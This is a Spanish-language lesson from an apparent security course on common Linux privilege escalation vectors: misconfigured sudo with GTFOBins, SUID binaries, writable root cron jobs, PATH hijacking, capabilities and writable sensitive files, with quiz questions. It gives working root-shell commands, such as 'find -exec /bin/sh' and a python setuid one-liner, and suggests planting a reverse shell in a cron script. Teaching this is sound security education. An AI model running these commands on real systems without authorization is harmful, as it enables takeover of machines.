# 🪜 Vectores comunes de escalada

<img src="../0-assets/02-vectores.svg" alt="Vectores de escalada" width="100%">

---

## 🎯 Objetivos de aprendizaje

- Abusar de sudo mal configurado con GTFOBins
- Explotar binarios SUID
- Aprovechar cron jobs y PATH hijacking
- Usar capabilities y archivos escribibles

---

## 🔓 sudo mal configurado

`sudo -l` muestra qué puedes ejecutar como root. Si puedes correr un programa que **escapa a una shell**, eres root:

```bash
sudo -l
# (ALL) NOPASSWD: /usr/bin/find
sudo find . -exec /bin/sh \; -quit        # ← shell de root (GTFOBins)
```

**GTFOBins** da el truco exacto para cada binario (`vim`, `less`, `awk`, `python`, `tar`...). Casi cualquier programa potente, si lo puedes correr como sudo, da root.

---

## 🧨 Binarios SUID

Igual, pero con el bit SUID en vez de sudo:

```bash
find / -perm -4000 -type f 2>/dev/null
# /usr/bin/find con SUID → GTFOBins (sección SUID)
./find . -exec /bin/sh -p \; -quit
```

El `-p` preserva los privilegios. GTFOBins tiene una sección **SUID** por binario.

---

## ⏰ Cron jobs

Tareas programadas que corren **como root**. Si puedes **modificar** el script que ejecutan, inyectas tu código:

```bash
cat /etc/crontab
ls -la /etc/cron.*
# ¿Un script ejecutado por root es escribible por ti?
```

Si `/opt/backup.sh` lo corre root cada minuto y tú puedes escribirlo, añades una reverse shell y esperas.

**pspy** (sin privilegios) muestra los procesos y cron que se ejecutan, revelando estas tareas.

---

## 🛣️ PATH hijacking

Si un script o binario SUID llama a otro comando **sin ruta absoluta** (`tar` en vez de `/bin/tar`), controlas qué se ejecuta manipulando el **PATH**:

```bash
# El binario llama a "service" sin ruta
echo '/bin/bash' > /tmp/service
chmod +x /tmp/service
export PATH=/tmp:$PATH
./binario_suid           # ejecuta tu "service"
```

---

## 🎖️ Capabilities

Las **capabilities** dan permisos concretos sin SUID completo. Algunas permiten escalar:

```bash
getcap -r / 2>/dev/null
# /usr/bin/python3 = cap_setuid+ep  → ¡root!
./python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

`cap_setuid` en Python, Perl o un binario propio es root directo.

---

## 📝 Archivos escribibles sensibles

Archivos que, si puedes escribir, dan root:

| Archivo | Abuso |
| --- | --- |
| `/etc/passwd` escribible | Añadir un usuario root con hash propio |
| `/etc/shadow` legible | Crackear hashes (semana 15) |
| `/etc/sudoers` escribible | Darte sudo |
| Script de root escribible | Inyectar código |

```bash
# Buscar archivos escribibles por tu usuario
find / -writable -type f 2>/dev/null | grep -v /proc
```

---

## ✅ Comprueba que entendiste

1. ¿Cómo escalas si `sudo -l` muestra un binario de GTFOBins?
2. ¿Qué condición hace explotable un cron job de root?
3. ¿Qué es PATH hijacking y cuándo funciona?

[← Fundamentos](01-fundamentos-privesc-linux.md) · [Siguiente: Kernel y servicios →](03-kernel-servicios.md)